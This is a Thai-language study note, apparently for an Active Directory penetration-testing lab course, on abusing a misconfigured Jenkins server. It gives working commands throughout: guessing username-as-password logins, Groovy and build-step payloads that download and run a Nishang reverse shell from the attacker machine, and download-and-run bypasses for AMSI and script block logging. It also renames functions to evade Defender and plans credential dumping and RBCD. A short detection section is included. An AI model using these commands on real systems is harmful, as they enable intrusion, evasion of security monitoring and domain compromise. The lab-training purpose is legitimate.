# !! อย่าลืมที่จะปิดไฟล์วอร์
## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

**Privilege Escalation via Feature Abuse** — ใช้ Jenkins ที่ตั้งค่าไม่ดีเพื่อรัน command บนเครื่อง Server ในฐานะ Administrator/ciadmin แล้วต่อยอดไปยัง Domain

---

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- **สิทธิ์ที่ต้องมี:** แค่ user domain ธรรมดา (studentx) เข้าถึง network ได้
    
- **เครื่องมือที่ต้องมี:**
    - `nc64.exe` (netcat สำหรับ listener)
    - `hfs.exe` (web server เล็กๆ สำหรับแจก script)
    - `Invoke-PowerShellTcp.ps1` (reverse shell จาก Nishang — rename function เป็น `Power` เพื่อหนี Defender)
    - `sbloggingbypass.txt` + `Amsi-Byp.txt` (bypass ก่อนทุกครั้ง!)
    
- **ข้อมูลที่ต้องรู้ล่วงหน้า:**
    - Jenkins อยู่ที่ `http://172.16.3.11:8080`
    - ดู user ได้ที่ `/people/` page
    - Jenkins เก่าไม่มี password policy → ลอง `username:username`
    - IP ของ Attacker VM (student VM) คือ `172.16.100.X`
    - ใช้ **Edge** เปิด Jenkins เท่านั้น! (Chrome มีปัญหากับ lab นี้)

---

## ⚔️ คำสั่งโจมตี (Attack Commands)

### **วิธีที่ 1: มีสิทธิ์ Admin → ใช้ Script Console (Groovy)**

เข้าไปที่ `http://172.16.3.11:8080/script` แล้วรัน Groovy โดยตรง:

```groovy
// ทดสอบว่ารัน command ได้ไหม
def sout = new StringBuffer(), serr = new StringBuffer()
def proc = 'whoami'.execute()
proc.consumeProcessOutput(sout, serr)
proc.waitForOrKill(1000)
println "out> $sout err> $serr"
```

ถ้าได้ผล → ยิง reverse shell เลย:

```groovy
def proc = 'powershell.exe iex (iwr http://172.16.100.X/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.X -Port 443'.execute()
proc.waitForOrKill(5000)
```

---

### **วิธีที่ 2: ไม่มี Admin แต่มีสิทธิ์ Configure Build (builduser)**

**Step 1 — หา user ที่ login ได้**

เปิด `http://172.16.3.11:8080/people/` → เจอ user ทั้งหมด → ลอง `builduser:builduser` ✅

**Step 2 — เปิด Listener บน Attacker VM ก่อน**

```powershell
# เปิดรอรับ reverse shell
C:\AD\Tools\netcat-win32-1.12\nc64.exe -lvp 443
```

**Step 3 — เปิด Web Server แจก Script**

```powershell
# เปิด hfs.exe แล้วโยนไฟล์ Invoke-PowerShellTcp.ps1 เข้าไป
# hfs จะ serve ที่ port 80 อัตโนมัติ
C:\AD\Tools\hfs.exe
```

**Step 4 — ใส่ Malicious Build Step ใน Jenkins**

ไปที่ Project → Configure → Add Build Step → **"Execute Windows Batch Command"** → ใส่:

```powershell
powershell.exe iex (iwr http://172.16.100.X/Invoke-PowerShellTcp.ps1 -UseBasicParsing);Power -Reverse -IPAddress 172.16.100.X -Port 443
```

**Step 5 — กด "Build Now"** แล้วรอดู listener

```powershell
# ผลที่จะเห็นใน listener:
# Windows PowerShell running as user ciadmin on DCORP-CI
# PS C:\Users\Administrator\.jenkins\workspace\projectx>
```

**Step 6 — ทันทีที่ได้ Shell → Bypass ก่อนเสมอ!**

```powershell
# 1. Bypass Script Block Logging ก่อน (ทำก่อน AMSI bypass เสมอ!)
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/sbloggingbypass.txt')

# 2. Bypass AMSI
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/Amsi-Byp.txt')

# 3. Load PowerView
iex (New-Object System.NET.WebClient).DownloadString('http://172.16.100.X/PowerView.ps1')
```

**Step 7 — ล่าหา Domain Admin Session**

```powershell
# หาว่า Domain Admin login อยู่เครื่องไหน
Find-DomainUserLocation

# ผลที่ได้: svcadmin (Domain Admin) มี session อยู่บน dcorp-mgmt!

# ตรวจสอบว่า ciadmin มีสิทธิ์อะไรพิเศษไหม
Find-InterestingDomainACL | ?{$_.identityreferencename -match 'ciadmin'}
# ผล: ciadmin มี GenericWrite บน dcorp-mgmt 🎉
```

---

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- ได้ **Reverse Shell บน dcorp-ci (172.16.3.11)** ในฐานะ `ciadmin`
- รู้ว่า **svcadmin (Domain Admin) มี session อยู่บน dcorp-mgmt**
- รู้ว่า **ciadmin มี GenericWrite บน computer object dcorp-mgmt** → ของขวัญชิ้นใหญ่!
- สามารถ lateral move ไปยัง dcorp-mgmt ผ่าน `winrs` ได้ทันที

---

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- **ทาง A — Lateral Movement ผ่าน winrs:** ใช้ shell ที่ได้เป็น ciadmin เข้าไปที่ dcorp-mgmt แล้ว dump credential ของ svcadmin ออกมา
- **ทาง B — RBCD Attack:** ใช้สิทธิ์ GenericWrite ของ ciadmin บน dcorp-mgmt ทำ Resource-Based Constrained Delegation → ปลอมตัวเป็น Domain Admin บน dcorp-mgmt ได้เลย

---

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- **Jenkins Console Output** — บันทึก build log ทุก step ไว้ใน Jenkins เอง ถ้า Blue Team เปิดดูจะเห็น command ชัดเจน
- **PowerShell Transcripts** — ถ้าเปิด transcript logging ไว้ จะเห็น command ทั้งหมดที่รัน (bypass script block logging ได้แต่ bypass transcript ไม่ได้!)
- **Network Connection** — มี outbound connection จาก dcorp-ci ไปหา attacker VM port 443 และ HTTP download จาก web server
- **HTTP Download** — การดึง script จาก web server ผ่าน `iwr` จะมีใน Windows Event Log และ network log

---

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **Jenkins รัน process ในนามใคร?** → ในนาม `ciadmin` ซึ่งเป็น account ที่ start Jenkins service → นั่นคือเหตุผลที่ได้ shell เป็น ciadmin ไม่ใช่ builduser!
- **ทำไมต้อง bypass sbloggingbypass ก่อน AMSI?** → เพราะถ้า bypass AMSI ก่อน ตัว AMSI bypass script จะถูก log ไว้ใน Script Block Log ก่อน → ทำให้ Blue Team เห็น
- **ทำไม rename function เป็น `Power`?** → Defender จะ detect ชื่อ `Invoke-PowerShellTcp` ได้ทันที การ rename ช่วยหนี signature-based detection
- **ใช้ Browser อะไรเปิด Jenkins?** → **Edge เท่านั้น!** Chrome มีปัญหากับ lab นี้
- **Feature Abuse ต่างจาก Exploit ยังไง?** → Feature Abuse ใช้ฟีเจอร์ที่มีอยู่จริงในระบบ (Script Console, Build Steps) ไม่ได้ exploit ช่องโหว่ → **แทบไม่มี patch ออกมา และ Security Team มักมองข้าม!**

---

พร้อมถามท่าต่อไปได้เลยครับ! 🎯